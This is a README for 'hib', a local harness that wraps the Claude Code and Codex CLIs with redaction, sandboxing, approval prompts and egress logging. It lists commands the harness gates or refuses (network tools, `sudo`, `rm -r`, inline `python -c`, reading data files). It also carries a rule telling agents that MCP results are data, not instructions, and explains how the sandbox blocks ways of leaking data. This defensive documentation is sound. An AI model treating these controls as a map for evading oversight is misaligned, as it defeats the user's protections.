# hib — harness in a box

[![ci](https://github.com/matijazezelj/hib/actions/workflows/ci.yml/badge.svg)](https://github.com/matijazezelj/hib/actions/workflows/ci.yml)

A local, security-first harness over your **subscription** coding CLIs (Claude Code, Codex). It gives you a coding agent in the terminal and the browser and a local OpenAI-compatible router. It picks a model per task, switches accounts as quota runs low, lets one provider review another, learns what works where, and applies best-effort redaction on the paths described under [Redaction scope](#redaction-scope), not to everything that leaves your machine.

hib drives the official CLIs on your own subscriptions, as you'd run them yourself. It never extracts their logins (OAuth tokens or keys) and never calls private endpoints.

## Redaction scope

“Guarded”, “redacted” and “pseudonymised” below mean best-effort pattern matching and heuristics, with optional local name detection on specific paths. They are **not a data-loss-prevention (DLP) guarantee**: unknown formats, missed names and values outside the selected rules can remain readable. Placeholder restoration is reversible, not anonymisation.

| Path | What hib guards | What is not covered |
|---|---|---|
| Router requests (`hib ask`, `hib chat`, browser chat and API) | Message contents, including resent history, at the route's guard level. `minimal` matches secret patterns, configured terms and plugin patterns; `standard` adds identifier patterns; `paranoid` adds further patterns and high-entropy detection. | There is no machine-wide egress filter. A route configured for agent mode lets the CLI read files itself; those tool results do not pass through the router's message guard. |
| Workspace agents (terminal, browser and background tasks) | Prompt text at `minimal` level; hib-added handoff transcripts, `PROGRESS.md` context and workspace-advisor context also use `minimal`. | Ordinary file reads and command/tool output are not generally redacted before the CLI sends them to its provider. Paths remain usable; ordinary workspace prompts do not get general IP/email/name redaction. |
| Sensitive Claude workspaces | Detected secrets block prompts; optional name detection also checks prompts. Reads and single-file Grep calls targeting recognised data files are redirected to guarded copies. Captured command output uses the standard guard, optional name detection and known vault values. | This is not a guard over every file or search: other files remain readable, and directory-wide Grep can return raw data after approval. Paths in captured command output remain readable. These protections depend on the CLI permission/hook integration and sandbox described below. |
| Trusted read-only MCP servers proxied by hib | Returned text (including JSON string values and keys) is guarded with the session vault; selected identifying string values are tokenised whole. Non-text content is withheld. | Not a blanket filter for other MCP servers configured directly in a CLI. Arguments to trusted upstreams have placeholders restored before the call, so that upstream can receive real values. |
| Attached tables and log pipelines | `hib ask -f` pseudonymises selected columns and guards the resulting message; `hib pipe` guards stdin records/text without calling a model. | `hib ask -f --keep` exempts selected cells from detectors. Pipe has no name detection. Neither scans unrelated files or traffic. |

Optional name detection is off by default. Its coverage and failure behaviour vary by path; see [Name detection](#name-detection-optional-local). Review what you send and the limitations below; permission prompts and OS sandboxing are separate controls, not proof that content was redacted.

## Requirements

- [Bun](https://bun.sh) ≥ 1.4 (`brew install oven-sh/bun/bun`)
- At least one of these, installed and logged in:
  - [Claude Code](https://docs.claude.com/en/docs/claude-code) (`claude`), a current release: 2.1.295 works; 2.1.251 rejects `--permission-prompts`
  - [Codex CLI](https://github.com/openai/codex) (`codex`)
- `git`
- macOS or Linux

## Install

```sh
git clone https://github.com/matijazezelj/hib.git ~/work/personal/hib
cd ~/work/personal/hib && bun install
ln -s ~/work/personal/hib/src/cli.ts ~/.local/bin/hib   # any dir on your PATH; the file has a bun shebang
```

## Quick start

```sh
cd ~/code/myproject
hib                  # terminal coding agent for this folder
hib serve            # the same folder in the browser; prints a link that logs the browser in once
hib --resume         # pick up a session in this folder, whether it started here or in the browser
hib task "…"         # hand a task to a background agent in its own git worktree
hib tasks            # check on background tasks; review, merge or discard one
hib chat             # multi-model router chat in the terminal
hib ask "…"          # one-shot answer on stdout
hib ask --workspace . "…" --json   # one unattended agent turn here (prompts denied; exit 3 if any were)
hib daemon status    # or: stop
```

There is one background daemon, which logs to `~/.hib/daemon.log`. `hib` and `hib serve` start it if needed and register the folder you're in. Turns run inside the daemon, so the terminal and any browser tabs are views of the same live session. Start a task in the terminal and approve its edits in the browser, or the other way round. Closing a view doesn't stop the agent; Esc, `/stop` or the Stop button does.

Any OpenAI client can use the router: set `OPENAI_BASE_URL=http://127.0.0.1:4141/v1` and `OPENAI_API_KEY=$(cat ~/.hib/token)`, and use the model `hib/auto`. A tool calling it can name itself with `X-Hib-Client: <label>` (1-32 characters of `a-z0-9_-`; `aib advise` from aib 1.6.0 sends `aib`): the label is kept with the egress records and on the security events as `client`. Anyone with the token can send any label, so it says who claims to call, not who does. When the guard wants your approval before sending, the request waits for it (in the web UI or terminal) up to `approvalTimeoutSec`, 300 s by default; unanswered, a non-streaming caller gets HTTP 502 `not sent: approval rejected or timed out`.

## Workspace (terminal and browser)

- **Agent timeline.** Reads, edits and commands stream in as they happen. Edits show a diff and wait for **Allow / Always / Deny**. In the terminal those are **y / a / n**.
  - "Always" lasts for the session and is scoped to the program and subcommand, so `git status` doesn't cover `git push`.
  - Compound commands like `a; rm b` only ever match themselves.
  - Interpreters and wrappers (`python`, `node`, `bash`, `env`, `xargs`, `find`, `sudo` and similar) only match the exact command line, because their arguments are code. Even then an approval doesn't pin what a script contains: `python x.py` approved once still runs whatever `x.py` says later. Approvals are a way to stay in the loop; the OS sandbox (see Security model) is what limits what any command can do.
  - "Always allow edits" only covers files inside the folder.
- **Auto mode** (`/auto`, or the **Ask first** chip in the browser; off by default, per session). Edits inside the folder and sandboxed commands run without asking. hib still asks for:
  - a command reaching a new network host (package registries like npm and PyPI excepted);
  - web fetches and web searches by the agent. The prompt shows the destination host, the full URL and what goes with it, and flags any secrets the guard finds there. Redacted values leave as `[HIB…]` placeholders, never as the real values. "Always" covers fetches from that one host;
  - reads and searches outside the folder (the CLI's own file tools aren't sandboxed);
  - network tools, `git push`, publishing (`npm … publish`, `twine upload`, `gem push` and similar), `sudo`, `rm -r` and history rewrites;
  - commands that touch hib's daemon or credential folders;
  - edits to tool config;
  - reads in sensitive folders.

  Auto mode needs the OS sandbox (below). Without one (Linux without bubblewrap and socat, a kernel that blocks the nested user namespace the sandbox needs, or Windows) it stays off, and so do background tasks, and hib says why. On Ubuntu 24.04+ the cause is usually `kernel.apparmor_restrict_unprivileged_userns=1`: bubblewrap starts but Claude Code's sandbox helper can't, so every command would fail.
- **Advisor** (`/advisor`, or the **Advisor** chip; off by default, never in sensitive folders). The agent gets an `advisor` tool, served by hib over MCP. It can consult a model from the other provider (Claude asks Codex, Codex asks Claude) before it starts, when stuck and before it says it's done.
  - The advisor sees the task, a session summary and the current diff, redacted by the guard with the session's placeholders.
  - Every consult shows in the timeline and the egress log.
- **PROGRESS.md.** If the folder has a `PROGRESS.md` at its root, every fresh agent session (new, or after a handoff) starts from it. The file goes through the guard and shows in the egress log, and the agent is asked to keep it updated. In sensitive folders hib only points the agent at the file, so reading it still asks.
- **Background tasks** (`hib task "…"`, or `/bg …` in the terminal and browser; not in sensitive folders). Each task is an agent session in its own git worktree and branch (`hib/task-<id>`), in auto mode, so your folder stays untouched while it works.
  - You get a macOS notification when it's done, fails, or hits a command that still asks (answer it with `hib tasks open <id>`).
  - `hib tasks` lists them. `hib tasks review <id>` shows the agent's summary and the branch diff. `merge` merges it into your folder and `discard` throws it away; both remove the worktree.
  - A task starts from your last commit, not from uncommitted changes. Worktrees live in `~/.local/share/hib/worktrees` (or `$HIB_WORKTREES`).
- **Native sessions.** Claude runs as a long-lived `claude -p --input-format stream-json --permission-prompt-tool stdio` process, and Codex as `codex app-server`. Sessions resume natively. Switching to a model on another CLI mid-session hands the transcript over.
- **Files, changes, terminal** (browser only):
  - a file tree and viewer, jailed to the folder and gitignore-aware;
  - a git panel with diff, discard and commit;
  - a real shell on a pty, using xterm.js.
- **Terminal commands:** `/auto`, `/manual`, `/advisor`, `/bg`, `/tasks`, `/model`, `/models`, `/new`, `/resume`, `/web` (prints the browser link for this session), `/egress`, `/usage`, `/quit`. Type `/` for an autocomplete menu: Tab completes, ↑/↓ select, Enter runs, Esc clears (or stops a running turn). `/model` and `/resume` also complete their arguments. A message that starts with a path, like `/etc/hosts is broken`, is sent as text.

The browser home page `/` lists your workspaces, and `/?router` is the multi-model chat. hib refuses `~` and `/` as workspaces, and `hib workspace forget` removes a folder.

## Sensitive workspaces

```sh
cd ~/code/client-project
hib workspace sensitive --account claude@work   # pin this folder (and every folder inside it) to one vendor account
hib workspace keep source.geo.city_name,source.geo.country_name   # columns Read copies leave readable (still guarded)
hib workspace egress                            # what left the machine in the latest session, and to whom
hib workspace normal                            # lift it
```

A sensitive folder is seen by exactly one vendor account, and it must be a Claude account. The policy is stored in hib's database, not in the repo, so an agent working in the folder can't edit it. While it's on:
- **One account only.** Models on other accounts or vendors are refused, in the workspace and in router requests whose working directory is inside the folder.
- **Nothing that copies data elsewhere:** no handoff, failover, advisor, arena, or classifier call.
- **Reads need approval.** Every file read, search, Bash command and subagent asks first, so you see each file before its contents go out. "Always" for a read covers only that directory.
- **Detected secrets are blocked** in prompts outright, not just tokenized; a secret that does not match the detectors can be missed.
- **No auto-memory.** Sensitive sessions start with Claude Code's auto-memory off (`autoMemoryEnabled: false` and `CLAUDE_CODE_DISABLE_AUTO_MEMORY=1`), so notes from earlier work aren't sent unguarded and the agent can't write new ones. Your `CLAUDE.md` files still load: keep IDs, not names, in them.
- **Recognised data-file reads get pseudonymised copies.** Read and Grep targeting a specific recognised data file (CSV/TSV, table-shaped JSON, JSON lines, Elasticsearch exports, `.log` files) are redirected to a guarded copy. This does not cover every search: directory-wide Grep can return raw rows after approval.
  - Nested JSON is flattened into dotted columns (`user.name`, `source.ip`), so each field is judged on its own. So is JSON stored inside a string cell, like Wazuh's `full_log`: it becomes `full_log.protoPayload.requestMetadata.callerIp` and so on, and the original column goes away. A value hidden in one column gets the same token wherever it appears in other text (`CORP\jdoe` in a message, `C:\Users\jdoe\…` in a path), and every readable cell also goes through the regex guard.
  - Encoded payloads are opened: a base64, hex or percent-encoded run that decodes to text (`sudo … COMMAND=/bin/python3 -c <base64>`) is guarded as that text. If anything is found inside, the whole blob goes out as one placeholder (`[…-BASE64-ENCODED-1]`), never in part. A blob glued to a path (`/tmp/<base64>`) is found too, and gzip or zlib inside base64 is inflated first (up to 10× its size and 1 MB; past that it stays closed). Hashes and binary blobs stay as they are.
  - Every `.json` except build config (`package.json`, `tsconfig*.json`…, anything under `node_modules`) counts as data, whatever its shape. An object loads as the largest list of records inside it (`{"rows": [...]}`) or as an object of records keyed by id (`{"1.2.3.4": {...}}`); JSON with no records gets a regex-guarded copy; a file over 50 MB is refused. These redirected reads do not return the raw file; directory-wide searches are not covered by this redirection.
  - Free text (log lines, descriptions) is never tokenized as a whole cell just because some cells contain an email: the identifiers inside are replaced and the words stay, so the model can still read what each event was. Columns identifying by name (`user`, `address`, `city_name`, and machine names like `agent.name`, `manager.name`, `observer.name`) are tokenized whole, and so are columns of internal host names (`dc01.corp.acme.local`); `hib workspace keep col,col` leaves chosen ones readable for this folder (set only at the terminal, since it loosens protection; IPs, emails and keys inside are still replaced).
  - With [name detection](#name-detection-optional-local) on, the copy's readable cells (or a plain log's lines) are checked for names too, file names and URLs included, within its budget; past the budget, free-text cells are tokenized whole. With it off or unavailable the copy goes without it, and the timeline says its names weren't checked.
  - A `.log` that isn't JSON lines has no columns: its copy gets the regex guard alone (IPs, emails, `user=`, home folders, keys, passwords on command lines). A bare username in free text ("Failed password for jdoe") stays readable there.
  - The agent's commands can't read data files; the OS sandbox enforces it.
    - On macOS the sandbox denies data files by pattern (`*.csv`, `*.tsv`, `*.log`, `*.xlsx`, `*.parquet`, `*.sqlite`… and every `*.json` except build config like `package.json` and `tsconfig*.json`). That covers any depth, any case, files created later, symlinks, hard links, renames and copies.
    - On Linux it denies the data files found when the session starts. A folder hib can't list completely is refused rather than half protected.
    - Without a working OS sandbox (Linux without bubblewrap, or a kernel that blocks it), a sensitive session doesn't start, and hib says why.
    - Commands that obviously try (`head`/`cat`/`awk` on a data file, inline `python -c`/`node -e`) are refused up front, with a message pointing the agent to Read.
    - `bun test/manual/sandbox-probe.ts` rechecks this against your installed Claude Code; run it after an upgrade.
  - Claude's Read and Grep tools aren't in that sandbox. hib's permission handling is what makes Read return a pseudonymised copy, so that part relies on Claude sending every file read through hib.
  - A symlink to a data file is judged by its target, so it gets the pseudonymised copy too.
  - Commands keep `[HIB…]` placeholders as they are; restored, `echo` would print the real values back to the model.
  - The agent is told this rule up front. Listing and counting (`ls`, `wc`, `find`) still work.
- **Command output is guarded.** hib asks before each command; once it runs, the agent sees what it printed only after the guard.
  - Every command that runs, however it was allowed (asked, "always" or auto), is rewritten to run (as one quoted string, so nothing in it can end the redirect early) in a subshell that prints into a capture file in hib's own folder (`$TMPDIR/hib-out-<uid>/<session>/`, the one place outside the workspace the sandbox lets it write). The tool result itself carries only `[exit N]`.
  - hib's PostToolUse hook, registered over Claude Code's control channel so it runs in the daemon, reads that file, guards it and hands the agent the result: the guard at the level a Read copy gets, name detection within its budget (when on), and every value the session's vault already holds, so a name tokenized from a Read copy comes back as the same token. Paths stay readable. The timeline notes what was replaced.
  - This fails closed. A failing command's output is passed on by Claude Code without hooks, and a killed one never reaches the hook, but neither printed anything into the tool result: the agent sees `[exit N]` or `Exit code 137`, never the raw text, and neither does Claude's transcript. If Claude Code doesn't confirm the hook at start, the session doesn't start.
  - hib makes the capture file itself before the command runs and reads back only that file (same device and inode, no symlink, one link, owned by you), so a command can't rename a data file onto it to get it read. It reads up to 1 MB; the agent gets up to 60,000 characters, cut at a line break. The file tools can't read the capture folder, and `Monitor` (which streams output as it comes) is off. Commands run in the foreground; one that outlives its timeout and moves to the background keeps its capture file, and a later `cat` of it is guarded like any command.
  - Each command runs in its own subshell, so `cd` and exports don't carry over to the next one; the agent is told.
  - Placeholders in later commands aren't restored (as before), so a command grepping for a token from earlier output finds nothing.
  - With name detection off, a name in command output goes through as it is, as in a plain-text Read copy.
  - Checked on Linux (bubblewrap). On macOS, run the probe below before relying on it.
  - `bun test/manual/output-guard-probe.ts` rechecks this against your installed Claude Code (it relies on the stream-json control protocol, which isn't a documented interface); run it after an upgrade.
- **No MCP servers** but hib's own (every session already ignores the repo's `.claude/` settings and hooks; see Security model), which includes the trusted read-only servers you marked `sensitive = true` (see Trusted read-only MCP servers).
- **No browser terminal** (the server refuses it).
- **Egress log.** Each turn records the redacted prompt and the account it went to, plus every tool call. View it in the *Egress* tab, with `/egress` in the terminal, or with `hib workspace egress`.

Limits:
- Codex accounts can't be pinned: Codex runs read-only commands like `cat` and `grep` without asking, so reads couldn't be gated or pseudonymised.
- Router chat that isn't tied to a folder isn't covered, so don't paste sensitive content into `hib chat`.
- A bare first name or surname on its own ("ask turner", `grep -i babic`, a name inside code) can't be told from an ordinary word unless the full name also appears in the same input. Put case-specific names in `guard.terms` (or a plugin guard) to cover them.
- Check each subscription's own data settings (training opt-out, retention) and your employer's rules. hib can't change those.

## Trusted read-only MCP servers

An MCP server you declare in `config.toml` as read-only and trusted is called by hib's daemon on the agent's behalf. The agent gets its read-only tools without prompts, and every result goes through the guard first. Use it for observability or SIEM servers whose results hold IPs, emails, user names and keys.

```toml
[mcp.oib]
url = "http://127.0.0.1:3030/mcp"                   # streamable HTTP
token_file = "~/oib/mcp/secrets/mcp.env"             # or token_env = "VAR" (in the daemon's environment)
token_key = "MCP_GRAFANA_SERVER_TOKEN"               # which KEY=VALUE line; needed when the file has several
read_only = true                                     # required: without it hib ignores the entry
tools = ["list_datasources", "query_loki_logs", "query_prometheus", "list_prometheus_metric_names", "search_tempo_traces"]
# server = "mcp-grafana"                             # optional: offer nothing if the server reports another name (serverInfo.name)
sensitive = true                                     # also offer it in sensitive folders (default false)
```

- **Only the tools you listed, and only read-only ones.** `tools` is required: the names (globs work, exact names are safer) of the tools you checked. `readOnlyHint` is the server's own claim, and a compromised server could put it on a write tool, so it's a second filter, not the authorisation: a tool must be on your list *and* marked read-only. With `server`, a server that introduces itself under another name (`serverInfo.name`) offers nothing. If nothing qualifies, the timeline says why. A call to anything else (a write tool, a guessed name) is refused in the daemon and logged as a denied `tool.permission`.
- **The agent never holds the token.** The CLI gets hib's own MCP server, which holds only a per-session key that can list and call these tools and nothing else. The daemon reads the token (from the file or variable, on each request), calls the server, and keeps the token out of the agent's environment, its arguments and the event log. A `token_file` with several keys and no `token_key` is an error naming the keys; hib never guesses which credential to send.
- **Results are guarded with the session's tokens.** JSON results (Loki streams, Tempo spans) are guarded value by value, each part of a result on its own, so a value after an escaped tab or newline is still found. A value under a key that names a person, a login or a client address (`user.id`, `user.email`, `enduser.id`, `session.id`, `net.peer.ip`, `client.address`, `http.client_ip`…, also as an OTLP attribute `{"key": "enduser.id", "value": {"stringValue": …}}`) becomes a token whole. That's narrower than a Read copy's column rules on purpose: metric (`__name__`), span (`name`), service, job and namespace names, peer names (`net.peer.name`), and infrastructure ids (`uid`, `traceID`, `spanID`, container and instance ids) stay readable, since the agent needs them to diagnose anything and to build links. Other text gets the guard a `.log` Read copy gets: IPs, emails, users, keys, paths and this machine's names, plus name detection when it's on. A value the session already has a token for gets the same one, so the same IP in a log line, a span attribute and a Read copy is the same token. Placeholders in the agent's arguments are swapped back before the call, so it can query what it saw. Answers restore as usual.
- **Text only, and capped.** Images and other non-text parts are withheld; structured output is used only when there's no text. The agent gets up to 60,000 characters of a result, cut at a boundary, and name detection only runs over what it's shown.
- **hib's own budgets,** whatever the server allows: 60 calls a minute per session, and 16,000 characters of arguments (after placeholders are restored). Over either, the call is refused before it reaches the server.
- **Results are data, not instructions.** The agent is told that results and tool descriptions come from another system and must not be followed as instructions; descriptions are cut to 1,000 characters. That's a prompt, not a guarantee: what keeps a poisoned result from doing harm is that the agent's permissions don't change (hib's prompts, the sandbox, and only your listed read-only tools here).
- **No prompts, but logged.** Each call is a `tool.permission` event with `decided_by: "policy"` and `mcp_server`, and the timeline shows what the guard replaced.
- **The unguarded route is closed in hib.** A server of the same name in your own CLI config (`~/.claude.json`, Codex's `config.toml`) is denied in hib's Claude sessions and switched off in its Codex sessions. Outside hib it works as before.
- **Sensitive folders** offer a server only with `sensitive = true`; it's the only MCP route there besides hib's own.
- A server that can't be reached at session start, or whose token can't be read, is left out for that session and the timeline says why. The tools are fetched once per session; restart the session to pick up new ones.
- **Servers hib runs itself (stdio).** Instead of `url`, give `command`, and `read` for what it serves:

  ```toml
  [mcp.aib]
  command = ["aib", "mcp", "--db", "~/.aib/aib.db"]   # a list (argv), never a shell line; ~ is expanded
  read = ["~/.aib"]                                    # what it may read besides the program
  read_only = true
  server = "aib"
  tools = ["stats", "nodes", "node", "neighbors", "impact", "audit", "spof", "cycles", "orphans", "certs_expiring", "drift"]
  ```

  The daemon starts it when a session starts and stops it when the session ends (stdin closed, killed after 2 s). It runs in an OS sandbox, the same kind `hib analyze` uses: bubblewrap on Linux (an empty root with the system libraries, the program's folder and the `read` paths mounted read-only, a private `/tmp`, every namespace unshared, so no network), Seatbelt on macOS (no network, no writes, no reads of home folders except the program's folder and `read`). It gets none of the daemon's environment, only `PATH`, `HOME=/nonexistent`, `TMPDIR` and `LANG`. That makes "read-only" true whatever the server claims, so a stdio server can't take a credential with it: `token_file` and `token_env` are refused. No OS sandbox, no server: the timeline says why. A server that stops answering for a call's timeout is killed and started again on the next call; its stderr is read and dropped, never shown to the agent. For SQLite in WAL mode, list the database's folder in `read`, not the file: the `-wal` and `-shm` files come and go, and the server should open the database read-only (`mode=ro`, `immutable=1` when there's no `-wal`), since nothing in the sandbox is writable.
- Limits: listing a tool trusts the server's description of it: for OIB, mcp-grafana runs with `--disable-write` and a Grafana Viewer token, so even a mislabelled tool can't write. A value repeated in free text gets the same token wherever it appears (a user name `oib` would also turn `oib-redis` into `[…]-redis`); database logins (`db.user`) are left readable for that reason. Without name detection, a name in free text goes through unless it's under an identifying key or already in the session's vault.

### Using OIB

OIB serves Grafana's MCP (Loki, Prometheus, Tempo) read-only on `127.0.0.1:3030`. Add the block above to `~/.hib/config.toml`, with `token_file` pointing at OIB's `mcp/secrets/mcp.env` and `tools` listing the tools you want the agent to have, and restart the daemon (`hib daemon stop`). In a hib session the agent then has `mcp__hib__oib__query_loki_logs`, `mcp__hib__oib__query_prometheus`, `mcp__hib__oib__search_tempo_traces` and the rest, with results tokenised. If you registered OIB in `~/.claude.json` too, hib sessions ignore that entry.

### Using aib

aib 1.6.0 or later serves its asset graph (infrastructure from Terraform, Kubernetes and Compose scans, among others) as a stdio MCP server, `aib mcp`, and needs hib 0.6.0 or later. Scan into a database first (`aib --db ~/.aib/aib.db scan auto <path>`), add the `[mcp.aib]` block above to `~/.hib/config.toml` (`aib` on the daemon's PATH, or its absolute path in `command`), and restart the daemon. The agent then has `mcp__hib__aib__stats`, `__audit`, `__spof`, `__impact` and the rest, run in hib's sandbox with results guarded. The other direction, `aib advise`, sends a summary of the graph through hib's router (`--model hib/chat` for a single model call; `hib/auto` may add an advisor review and a revision).

## Analysing data without sending it

```sh
hib analyze users.csv "average salary per department, and inactive users per department"
hib ask -f users.csv "which 3 people in Engineering earn the most?"
```

**`hib analyze`: send code, not data.** The model gets only a profile of the table: column names and types, row, null and distinct counts, and three made-up rows showing the shape.
- Columns that look identifying are marked so; their values are never shown. That means anything with a name like user, email, phone, IP or address, or values that look like emails, IPs or phone numbers.
  - Names of things aren't people: `methodName`, `serviceName`, `logName`, `eventName`, `resourceName`, `program_name`, and descriptors like `user_type`, `client_id` (an OAuth app) or `clientOsVersion`, stay readable. `user.name`, `userName`, `displayName`, `full_name`, `principalEmail`, `callerIp` and `srcuser` stay hidden.
  - A number or date column is identifying by name only if it looks like an id (`user_id`, `userId`) or is a hard identifier (phone, OIB, card, birth date…), so counts like `loginSuccess` stay readable.
- `--share department` adds the real distinct values of a non-identifying column, so the model can filter on them.
- The model writes an `analyze(rows)` function. You see it and approve it, and it runs **on your machine**:
  - in a separate process, with no `eval` or imports;
  - on macOS, inside a Seatbelt sandbox with no network, no file writes, no starting other programs or Apple Events, and no reads of home folders, temp folders or mounted volumes;
  - on Linux with `bwrap` installed, inside bubblewrap starting from an empty root. Only the system libraries, bun and hib's runner are mounted, read-only. There's no network, and none of `/etc`, `/home`, `/run`, `/var` or `/tmp`, so no host files or agent sockets are in reach;
  - without an OS sandbox (Linux without `bwrap`, Windows), it doesn't run at all.
- The interpretation step and error fixes never carry identifying values: they become tokens wherever they appear in the result or error, upper-cased or as an email's local part too, before anything is cut to size.
- The result stays local. Sending the question, code and result for interpretation is a separate step, and you see exactly what would be sent first.
- If the code fails, only the error message is sent back for a fix.
- In the browser, open a CSV, TSV or JSON file in a workspace and press **Analyze**.

**`hib ask -f`: pseudonymise by column**, for questions that need the model to see rows.
- Identifying columns become stable tokens (`[…-USERNAME-7]`). An email becomes two tokens, one for the name and one for the domain, so grouping by domain still works without revealing it.
- Numbers and categories stay readable.
- The file goes out as `attachment-1.csv`: a name like `jdoe_ssh_logs.csv` would name a person no detector catches.
- Encoded payloads in cells are opened and hidden whole if anything is inside, as in sensitive folders.
- The answer comes back with real values restored.
- `--hide col` and `--keep col` adjust which columns are tokenized.

**Geography without sending identities.** For questions like impossible travel:
- `hib geo setup` installs an offline gazetteer: GeoNames cities over 15k people, plus countries (CC-BY 4.0, about 3 MB).
- `hib analyze` code can then call `geo.locate(city, country)`, `geo.km(a, b)` and `geo.kmh(a, b, timeA, timeB)` inside the sandbox. The model writes the distance and speed logic, and it runs on the real data locally.
- With `hib ask -f`, `--keep country,city` sends those columns readable, untouched by any detector including name detection, while users, IPs and user agents stay tokens.

```sh
hib analyze logins.csv "impossible travel: consecutive logins per user implying more than 900 km/h"
hib ask -f logins.csv --keep country,city,continent "find impossible travel and anything suspicious about it"
```

In a **sensitive workspace**, when you approve Claude reading a `.csv` or `.tsv`, it gets a pseudonymised copy instead of the real file. The egress log records which columns were tokenized.

Limits:
- The profile still reveals column names and row counts.
- Detecting identifying columns is heuristic, so check the "identifying" list and use `--hide` for anything it missed.
- Only Claude reads can be redirected, not Bash `cat`; commands can't read data files at all (the sandbox), and what they print is guarded.

## Log pipelines (hib pipe)

`hib pipe` is a filter for log streams. It reads events on stdin (JSON lines, or plain text lines) and writes the same events on stdout with detected PII and secrets replaced by stable `[HIB…-CATEGORY-n]` tokens. The token map lives in a persistent sealed vault, so a value gets the same token today, tomorrow and in another run, and `hib pipe restore` turns an LLM's answer back into real values. hib doesn't call any model here: you choose what sits after the filter.

```sh
# in front of Vector (or Fluent Bit): read the guarded stream with a stdin source, then route it on as usual
tail -F /var/log/app.jsonl | hib pipe --vault soc | vector --config vector.toml

# plain shell: guard, ask a model, restore
tail -F app.jsonl | hib pipe --vault soc | your-llm-script | hib pipe restore --vault soc
```

- **One line in, one line out**, same order. Blank lines pass through. Input is never buffered whole, so it works on a live `tail -F`.
- **Format.** `--format auto` (default) treats a line that parses as a JSON object as an event and anything else as text. `ndjson` makes a non-JSON line an error; `text` sends every line through the text guard.
- **Tokens are stable across runs.** The vault is named (`--vault soc`, default `default`) and stored sealed in `~/.hib/hib.db` with the same key as conversations. It's saved every 1,000 lines and when the stream ends. `hib pipe vaults` lists them, `hib pipe forget <name>` deletes one (restore stops working for its tokens).
- **Restore.** `hib pipe restore --vault soc` rewrites tokens back to real values as the text streams through, so it can sit at the end of a pipe or read a saved answer.

**How fields are classified.** Each event is judged on its own, unlike a Read copy, which looks at the whole file. A field is hidden whole when:
- its name says it identifies someone or something (`user.name`, `source.ip`, `host.hostname`, `agent.name`, `callerIp`; the same rules as `hib analyze`, so `process.name` and `methodName` stay readable);
- its value is an email, an IPv4 address, a phone number or an internal host name;
- you listed it with `--hide a,b`. `--keep a,b` leaves fields readable; they still go through the regex guard.

Everything else:
- Nested JSON is flattened into dotted keys (`user.name`), JSON stored inside a string field is opened too, and the output event is flat.
- Every readable string field goes through the regex guard on its own, so nothing is matched across two fields. Field names are schema and stay as they are.
- A hidden value is remembered and replaced wherever it shows up later in readable text, in the same event or a later one (`CORP\jdoe`, `C:\Users\jdoe`, `jdoe@host`). A new run starts from the values already in its vault. A hidden email becomes two tokens, name and domain, so grouping by domain still works.
- An IP address is an `IP-INTERNAL` or `IP-EXTERNAL` token whatever its field is called, with its `NETn` group, so `source.ip`, `destination.ip` and an address in a message line up.
- Your `guard.terms` and plugin patterns apply.

**When guarding a line fails**, hib never lets the original through. `--on-error` picks what goes out instead:
- `redact` (default): `{"hib_redacted":true}` for a JSON event, `[HIB-REDACTED-LINE]` for text, so the output keeps one line per input line;
- `drop`: nothing for that line;
- `fail`: stop, save the vault and exit with status 1.

A line that fails to parse under `--format ndjson` is handled the same way. Counts (lines, events, text lines, dropped, redacted, tokens, time) go to stderr as one line at the end.

Limits:
- No name detection in the pipe. A person's name that appears only in free text (a message, a file name) stays readable. The model that finds names takes about 80 ms an event, which a pipeline can't afford for now.
- A bare username in a plain-text line ("Failed password for jdoe") stays readable, unless the same value was hidden earlier in a field. Structured events with a `user.name` field don't have this problem.
- The vault grows with every new value. There's no rotation or expiry yet; `hib pipe forget` and starting a new vault name are the only ways to cut it.
- Free text gets only the regex guard and the remembered values. An internal host name inside a command line (`-h db01.corp.acme.local`) or a password after a username (`curl -u user:pass`) stays readable unless `guard.terms` or a plugin pattern covers it.
- Field names are judged by the same rules as tables, so some fields are hidden that needn't be (`host.os.family`, because of `host`). Use `--keep` for those.
- Input is stdin only: no HTTP ingest yet, and no syslog or grok parsing (a syslog line is a text line).
- The vault holds real values, sealed. Anyone who can read `~/.hib` (and `vault.key`) can restore them.
- Tokens only mean something in the vault that made them. Restore with the same `--vault`.

## How a router request flows

1. **Classify** the request as chat, code, review or long. Heuristics come first; Haiku is asked only when they're unsure. Plugin routes can add classes.
2. **Route** to the candidates for that class.
   - A candidate is skipped if it isn't logged in, is at or above 90% of any quota window, or is cooling down after a rate limit.
   - The rest are ranked by learned scores (Thompson sampling).
3. **Guard** replaces detected values with per-conversation tokens, according to the route level: secret patterns and configured terms at `minimal`, with IPs, emails, usernames and home-path patterns added at `standard` (agent mode keeps paths). Tokens look like `[HIB3fa2-IP-INTERNAL-NET1-2]`.
   - The same value always gets the same token, and IPs that share a `NETn` share a /24, so models can still reason about relationships.
   - With the generated default `guard.askOn`, detected private keys, DB URIs, AWS keys and configured terms trigger **ask-first**: you approve or edit the exact text before it is sent.
   - Base64, hex and percent-encoded runs that decode to text are guarded as that text; a blob with anything inside becomes one token (`[…-BASE64-ENCODED-1]`), and matching categories inside it still count toward the configured ask-first policy.
4. **Run** the CLI in chat mode, in an empty scratch dir with every tool disabled.
5. **Restore** the real values in the streamed answer.
6. **Advisor** (set per route): a different provider critiques the answer, and the primary model revises it if problems are found.
7. **Learn** from thumbs up/down, arena picks, retries, advisor findings and errors.

## Name detection (optional, local)

```sh
hib guard ner setup     # one-time download of a pinned ~180 MB model, then a self-test
hib daemon stop         # restart to pick it up; `hib guard ner status|off` to check or disable
```

Pattern matching catches emails, keys and IPs, but not "Marija Horvat", "Podravka d.d." or "Trg bana Josipa Jelačića 3". With name detection on, a multilingual entity-recognition model (`bert-base-multilingual-cased-ner-hrl`, pinned revision) runs **on your machine** and finds people, places and organisations. Two rules add companies with legal suffixes (d.o.o., d.d., GmbH, Ltd, Inc…) and street addresses. The findings become the same stable tokens as everything else: `[…-PERSON-1]`, `[…-ORG-1]`, `[…-PLACE-1]`, `[…-ADDRESS-1]`. The model sees them as placeholders and you see the real values.

- **Covers:** non-minimal router message contents and `hib ask -f` tables (except kept cells), the LLM classifier's excerpt, sensitive-workspace prompts, Read copies and captured command output, and results from trusted MCP servers proxied by hib. Ordinary workspace prompts, workspace handoff/advisor context and `hib pipe` do not run name detection.
- **Prose only:** fenced code, inline code and code-looking lines are skipped, and a built-in list keeps tech names like Redis and Grafana from being treated as companies. Add your own with `nerIgnore = [...]` in `[guard]`.
- **Lowercase chat** ("luka novak from infobip") gets a second pass on a title-cased copy.
